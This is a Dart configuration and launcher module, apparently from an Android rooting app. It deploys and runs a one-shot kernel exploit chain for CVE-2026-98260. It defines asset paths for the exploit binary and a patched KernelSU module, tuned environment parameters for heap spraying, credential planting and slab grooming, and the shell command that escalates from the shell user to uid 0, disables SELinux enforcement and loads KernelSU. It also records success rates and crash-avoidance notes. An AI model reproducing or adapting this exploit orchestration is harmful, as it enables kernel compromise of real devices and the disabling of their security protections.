/// CVE-2026-98260 独立路线（ONE_SHOT 一发全链）的设备侧 env / 命令 / 资产清单。
///
/// 单独一个文件是为了**可单测**：这些字符串拼错了只会在真机上暴露（en 名写错
/// ⇒ rk98260 的 getenv 读不到 ⇒ 静默退回默认值），与 `x645_env.dart` 同样的道理。
///
/// 依据（真机 5/5 全链成功，§176：
/// `docs/98260/2026-12-24_§176_单boot成功率_外来分配抢页_离线改进.md` §7–§9；
/// §177：`docs/98260/2026-12-25_§177_rk98260改名_自研kopatch_KSU开关.md`）
/// · host 侧脚本 `work/tmp/rk98260_shot_wsl.sh`（§177；= 之前 `s174_chain_wsl.sh`）的 BASE（除下记覆盖项，逐字保留）
/// · 运行参数：ONE_SHOT=1 CHAIN_CAP=0 ATTEMPTS=30 MR_TIMEOUT=1800 STOP_ON_KSU=1
///   TRIPLE_COUNT=1 HALF_FALLBACK_AH=1 SLAB_MIN_MINE=28 FINIT_KO=/data/local/tmp/rk/module.ko
/// · PURITY_MIN=0 ⇒ runner **跳过** purity 看门狗循环（那是「外来进程抢页」的主因）
///
/// §177 改名 + 自研 kopatch 后：全部资产都在 `/data/local/tmp/rk/`（不再用 `/data/local/tmp/magic`）。
/// 二进制 `rk98260` 里写死的路径：`/data/local/tmp/rk/{rk98260_kopatch, ksu-template.ko,
/// syms_61258.txt, ksud_kernelsu.manager, libadbroot.so, module.ko, ksu_ready.ko, tiny,
/// ksu_load.log, finit.log}`（改了路径二进制找不到文件）。
library;

import 'version.dart' show kKsuForceFeatures;

/// 设备侧目录（与 64560 路线共用 /data/local/tmp/rk；§177 起 98260 的全部资产都在这里）
const String k98260RkDir = '/data/local/tmp/rk';

// —— rk98260 二进制硬编码 / 约定的设备路径（§177）——
const String k98260Bin = '$k98260RkDir/rk98260';                 // 原 mrc34（mr_clone.p5h）
const String k98260RunSh = '$k98260RkDir/rk98260_run.sh';         // 原 cabB.sh
const String k98260KoPatch = '$k98260RkDir/rk98260_kopatch';      // 自研 kopatch（替代 MagicRoot 的 ko_patch）
const String k98260Tiny = '$k98260RkDir/tiny';
const String k98260FinitKo = '$k98260RkDir/module.ko';
const String k98260KsuReadyKo = '$k98260RkDir/ksu_ready.ko';
const String k98260KsuLoadLog = '$k98260RkDir/ksu_load.log';
const String k98260FinitLog = '$k98260RkDir/finit.log';
const String k98260KsuTemplate = '$k98260RkDir/ksu-template.ko';
const String k98260Syms = '$k98260RkDir/syms_61258.txt';
const String k98260Ksud = '$k98260RkDir/ksud_kernelsu.manager';
const String k98260LibAdbRoot = '$k98260RkDir/libadbroot.so';

/// rk98260_run.sh 的日志文件（TAG 决定文件名；§177 改名：原 cab_<TAG>.log）
String chain98260CabLog(String tag) => '$k98260RkDir/rk98260_$tag.log';
String chain98260HelperLog(String tag) => '$k98260RkDir/rk98260_${tag}_h.log';
String chain98260Done(String tag) => '$k98260RkDir/rk98260_$tag.done';

/// 98260 资产的内容来源（PR #24 新方向：KernelSU 模板跟本机管理器版本走）
///
/// · [bundled]     —— 直接读 APK 内自带的 asset（rk98260 / runner / kopatch / tiny / module.ko）
/// · [template]    —— 运行期解析出的 KernelSU LKM 模板（下载/缓存/上传/内置兜底；与管理器版本校验过）
/// · [syms]        —— 运行期用「模板 UND + assets/kallsyms_6.12.58.bin.gz」生成的 syms 表
/// · [managerApk]  —— 从本机管理器 APK（`pm path me.weishu.kernelsu`）里现提取的
///                    `lib/arm64-v8a/{libksud.so,libadbroot.so}`；[C98260Asset.asset] 指向的
///                    内置 gz 只在「提取失败且管理器恰好是 v3.3.2」时作兜底（见 chain.dart）
enum C98260AssetSource { bundled, template, syms, managerApk }

/// 一个要部署到设备的资产（APK 内路径 → 设备路径）
class C98260Asset {
  /// APK asset key（rootBundle.load 用；[source] 不是 [C98260AssetSource.bundled] 时是兜底/校验种子）
  final String asset;

  /// 设备上的绝对路径
  final String path;

  /// APK 内是否 gzip 存放（部署时解压）
  final bool gz;

  /// 是否按 64560 路线那样把模块名 `pwn4`→`pwnX` 唯一化（同一 boot 允许多次加载）
  final bool uniqueModuleName;

  /// 内容来源（见 [C98260AssetSource]）
  final C98260AssetSource source;

  const C98260Asset(this.asset, this.path,
      {this.gz = true,
      this.uniqueModuleName = false,
      this.source = C98260AssetSource.bundled});
}

/// 98260 路线需要部署的全部资产（8 个）
///
/// §177 资产（9 件，全部落 `/data/local/tmp/rk/`）：
/// | 设备路径 | 来源 | 作用 |
/// |---|---|---|
/// | rk98260 | assets/98260/rk98260.gz | ONE_SHOT 全链二进制（§177 改名；§178 新建：pending 台账 + 禁 HOLD_MAX_S 自杀；md5 09d5ba57…，1,083,752 B） |
/// | rk98260_run.sh | assets/98260/rk98260_run.sh | 设备侧 runner（固定 env，跑 rk98260） |
/// | rk98260_kopatch | assets/98260/rk98260_kopatch.gz | 自研 kopatch：按当前 slide 打 KSU 模板（vermagic + SHN_ABS） |
/// | tiny | assets/98260/tiny | EXEC_TARGET（336B 死循环 stub） |
/// | module.ko | assets/module.ko | FINIT_KO（pwn4 模块） |
/// | ksu-template.ko | 运行期模板（下载/缓存/上传） | KernelSU LKM（跟本机管理器版本走）；`assets/ksu_template.ko.gz` 仅作 v3.3.2 默认兜底/单测种子 |
/// | syms_61258.txt | 运行期生成（模板 UND + 离线符号表） | 符号 link 地址表（v3.3.2 = 245 行）；`assets/98260/syms_61258.txt` 仅作兜底/单测种子 |
/// | ksud_kernelsu.manager | 本机管理器 APK 的 `lib/arm64-v8a/libksud.so` | ksud（子命令全套：install/feature/…/su）；内置 gz 仅 v3.3.2 兜底 |
/// | libadbroot.so | 本机管理器 APK 的 `lib/arm64-v8a/libadbroot.so` | KernelSU 的 libadbroot.so（ksud install --libadbroot 用）；内置 gz 仅 v3.3.2 兜底 |
const List<C98260Asset> k98260Assets = [
  C98260Asset('assets/98260/rk98260.gz', k98260Bin),
  C98260Asset('assets/98260/rk98260_run.sh', k98260RunSh, gz: false),
  C98260Asset('assets/98260/rk98260_kopatch.gz', k98260KoPatch),
  C98260Asset('assets/98260/tiny', k98260Tiny, gz: false),
  C98260Asset('assets/module.ko', k98260FinitKo,
      gz: false, uniqueModuleName: true),
  C98260Asset('assets/ksu_template.ko.gz', k98260KsuTemplate,
      source: C98260AssetSource.template),
  C98260Asset('assets/98260/syms_61258.txt', k98260Syms,
      gz: false, source: C98260AssetSource.syms),
  C98260Asset('assets/98260/ksud_kernelsu.manager.gz', k98260Ksud,
      source: C98260AssetSource.managerApk),
  C98260Asset('assets/98260/libadbroot.so.gz', k98260LibAdbRoot,
      source: C98260AssetSource.managerApk),
];

/// 「加载 KernelSU」开关的 env 键（§177 定稿；默认 1，关时才下发 `KSU_ENABLE=0`）。
///
/// 语义（rk98260 实现）：
///   · 开关**开**（默认）⇒ 照旧做 KSU 段（rk98260_kopatch → finit(ksu_ready.ko) → ksud 子命令 → su）；
///   · 开关**关** ⇒ rk98260 **跳过整个 KSU 段**，只做 ONE_SHOT 的 uid0 + enforce=0 + cap16。
///     ⇒ 关时才下发 `KSU_ENABLE=0`；开时不下发这个键（让 rk98260 用它的默认=开）。
const String k98260EnvKsuEnable = 'KSU_ENABLE';

/// §177 定稿的「启用 su」env（默认 1）：`SU_ENABLE=0` ⇒ rk98260 不做 su 验证，并执行
/// `ksud feature set su_compat 0`（不启用 sucompat）；开（默认）时不下发。
/// 注：§177 另有 `KSU_MODE`（默认 install；late-load 回旧行为）——本 App 不设（用默认）。
/// `KSU_FORCE_FEATURES` 会拼进 finit params 的 `force_feature=…`；本 App 固定下发
/// [kKsuForceFeatures]（`shell_su_adb_only:0`，v3.3.1 起有、v3.3.2 保留），语义与 64560 路线一致。
const String k98260EnvSuEnable = 'SU_ENABLE';

/// KSU `force_feature` 列表的 env 键（rk98260 拼成 `allow_shell=1 force_feature=%s`）
const String k98260EnvKsuForceFeatures = 'KSU_FORCE_FEATURES';

/// 98260 路线参数（默认 = §176 验证过的那套：P373–P379 5/5 全链）
class Chain98260Params {
  /// 同一 boot 内最多打多少发（ATTEMPTS）。命中率 ≈24%（命中）→ cap16 ≈64%（无外来抢页）；
  /// 30 发 ⇒ cap16 概率 ≈ 1-(1-0.15)^30 ≈ 99%（§176 表）。
  final int attempts;

  /// 整发上限秒数（MR_TIMEOUT，传给 rk98260_run.sh 里的 `timeout`）。
  final int mrTimeoutSec;

  /// 候选 slab 严格度（SLAB_MIN_MINE）。注：runner 里 `SLAB_MIN_MINE=$PURITY_MIN` 会覆盖，
  /// 而 PURITY_MIN=0（关看门狗）⇒ 实际下发 0（=不设下限）；保留该键以与真机配方逐字对齐。
  final int slabMinMine;

  /// finit 的自制模块路径（FINIT_KO）
  final String finitKo;

  /// 「加载 KernelSU 模块」开关（默认**开**；见 [k98260EnvKsuEnable]）。
  ///
  /// 关 ⇒ 跳过整个 KSU 段（不加载 kernelsu），只做 ONE_SHOT 的 uid0+enforce=0+cap16。
  final bool ksuEnabled;

  /// 「启用 su」开关（§177：`SU_ENABLE`；默认**开**）。
  ///
  /// 关 ⇒ rk98260 不做 su 验证，并执行 `ksud feature set su_compat 0`
  /// （KSU 模块照常加载、其余 KSU 初始化照跑）；开（默认）⇒ 下发不下发该键。
  final bool suEnabled;

  const Chain98260Params({
    this.attempts = 30,
    this.mrTimeoutSec = 1800,
    this.slabMinMine = 28,
    this.finitKo = k98260FinitKo,
    this.ksuEnabled = true,
    this.suEnabled = true,
  });

  /// 与 §176 §6 / §9 的「真机验证清单」逐项一致
  static const Chain98260Params verified = Chain98260Params();
}

/// 98260 路线的设备侧 env（有序 map，**无重复键** —— 重复会让 getenv 取到哪一个是运气）。
///
/// 两部分合并：`s174_chain_wsl.sh` 的 BASE（§174 起一直用）+ §176 的 ONE_SHOT 运行参数。
/// 与原脚本的差异只有：BASE 里 `CHAIN_CAP=1`/`ATTEMPTS=2` 被下面的 `CHAIN_CAP=0`/`ATTEMPTS=30`
/// 覆盖（env 里后写者赢；这里直接合并成单值，避免歧义）。
Map<String, String> chain98260EnvMap({
  required String tag,
  Chain98260Params p = Chain98260Params.verified,
}) =>
    {
      'TAG': tag,
      // host 端 s174 在命令行上加的两个诊断 dump（P373 的日志就是带它们的）
      'RAW_STREAM_DUMP': '1',
      'READBACK_DUMP': '1',
      // —— s174_chain_wsl.sh 的 BASE ——
      'PLANT_BOTH_CRED': '0',
      'TILE_FILL_ALL': '0',
      'ANCHOR_MIN_SYSCALL': '0',
      'SELF_ANCHOR_PROBE': '1',
      'POSTREAP_DIFF': '0',
      'POSTREAP_INPROC': '0',
      'ANCHOR_FIRST': '1',
      // ★ §178：**不下发 HOLD_MAX_S**（BASE 里的旧值 20 已删）。
      //   `HOLD_MAX_S=20` 会让「有 pending 僵尸 ⇒ 常驻 park」分支 20s 后 `_exit(0)`，
      //   把僵尸交给 init 收尸 ⇒ `release_task → cleanup_timerqueue → rb_erase(stale)` ⇒ panic 重启
      //   （§178 四份日志里 3 份重启就是这条路）。不下发 ⇒ rk98260 默认 0（不超时退出）。
      'FAST_REARM_ON_FREE': '1',
      'SELF_ANCHOR_PROC_SELF': '1',
      'HELPER_WAIT_MS': '0',
      'POSTREAP_STOP_SPRAY': '1',
      'NO_ORDER0_HALF': '1',
      'PC98260_POST_CHURN_WAIT_MS': '20000',
      'LEAK_TASK_OFFICIAL': '1',
      'LEAK_TASK_HELPER': '1',
      'HELPER_SELF_HOLD': '1',
      'SELF_FORK_ANCHOR': '1',
      'TASK_PICK': 'self_fork',
      'TASK_PICK_BY_TS_FIRST': '1',
      'SELF_HOLD_MON': '1',
      'MULTI_CRED_AT': '0x1e58',
      'TXQ_SELF': '0',
      'REALCRED_ZERO': '1',
      // ★ PURITY_MIN=0 ⇒ runner **跳过**每 0.3s fork grep/sed/tail 的看门狗循环
      //   （§176：那正是「命中后目标页被外来进程 mm_page_alloc 抢走」的主因）；
      //   因为 PMIN=0，runner 传给 rk98260 的 SLAB_MIN_MINE 也是 0。
      'PURITY_MIN': '0',
      // —— §176 的 ONE_SHOT 运行参数（P373–P379 同款）——
      'ONE_SHOT': '1',
      'CHAIN_CAP': '0',
      'ATTEMPTS': '${p.attempts}',
      'MR_TIMEOUT': '${p.mrTimeoutSec}',
      'STOP_ON_KSU': '1',
      'TRIPLE_COUNT': '1',
      'HALF_FALLBACK_AH': '1',
      'SLAB_MIN_MINE': '${p.slabMinMine}',
      'FINIT_KO': p.finitKo,
      // 「加载 KernelSU 模块」开关（默认开）：关时下发 `KSU_ENABLE=0`（跳过整个 KSU 段）；
      // 开时**不下发**（让 mrc34 用默认=开）。
      if (!p.ksuEnabled) k98260EnvKsuEnable: '0',
      // 「启用 su」（§177 `SU_ENABLE`）关时下发 `SU_ENABLE=0`（rk98260 不做 su 验证 +
      // `ksud feature set su_compat 0`）；开时不下发。
      if (!p.suEnabled) k98260EnvSuEnable: '0',
      // KernelSU v3.3.1+ 的 shell_su_adb_only：强制关掉，避免管理器打开它后
      // 脱离 adbd 的 shell（rk98260/Shizuku 就是）调 su 被内核拒绝。
      k98260EnvKsuForceFeatures: kKsuForceFeatures,
    };

/// 设备侧 env 串（`k=v` 以空格分隔；值里不含空格）
String chain98260Env({
  required String tag,
  Chain98260Params p = Chain98260Params.verified,
}) {
  final m = chain98260EnvMap(tag: tag, p: p);
  return m.entries.map((e) => '${e.key}=${e.value}').join(' ');
}

/// 整链启动命令（Shizuku shell 以 uid 2000 执行）。
///
/// 注意（§178）：有 pending 僵尸时 rk98260 会**常驻 park**（不退出）⇒ 这条命令（以及
/// `rk98260_run.sh` 的 `wait`）不会返回。App 侧不再等它返回：完成判据由 live reader
/// 读到 `SUCCESS` + `ksu_load.log` 全绿决定（`chain98260_log.dart::is98260LiveFinished`）。
///
/// 与 host 端 `rk98260_shot_wsl.sh` 的 `adb shell "cd /data/local/tmp/rk && env TAG=… … sh rk98260_run.sh"`
/// 等价；另外多做了两件事：
///   · `rm -f` 清掉上一发的 `rk98260_<TAG>.log` / `ksu_load.log` / `finit.log` / `ksu_ready.ko`
///     （★ ksu_load.log 与 finit.log 是 rk98260 用 O_APPEND 打开的，不清会把上一次的
///     `KSU_FINIT ok=1` / `SU_ID_RC=0` 混进本次解析 ⇒ 假成功）；
///   · 末尾 `echo __RC=$?` 回传壳返回码（正常跑完是 0）。
String chain98260LaunchCmd({
  required String tag,
  Chain98260Params p = Chain98260Params.verified,
}) =>
    'cd $k98260RkDir && rm -f ${chain98260CabLog(tag)} ${chain98260HelperLog(tag)} '
    '${chain98260Done(tag)} $k98260KsuLoadLog $k98260FinitLog $k98260KsuReadyKo && '
    'env ${chain98260Env(tag: tag, p: p)} '
    'sh rk98260_run.sh; echo __RC=\$?';

/// 语法上安全的 TAG（文件名 `rk98260_<TAG>.log` 用）：`p` + MMDD_HHMMSS
String new98260Tag([DateTime? now]) {
  final d = now ?? DateTime.now();
  String two(int v) => v.toString().padLeft(2, '0');
  return 'p${two(d.month)}${two(d.day)}_'
      '${two(d.hour)}${two(d.minute)}${two(d.second)}';
}
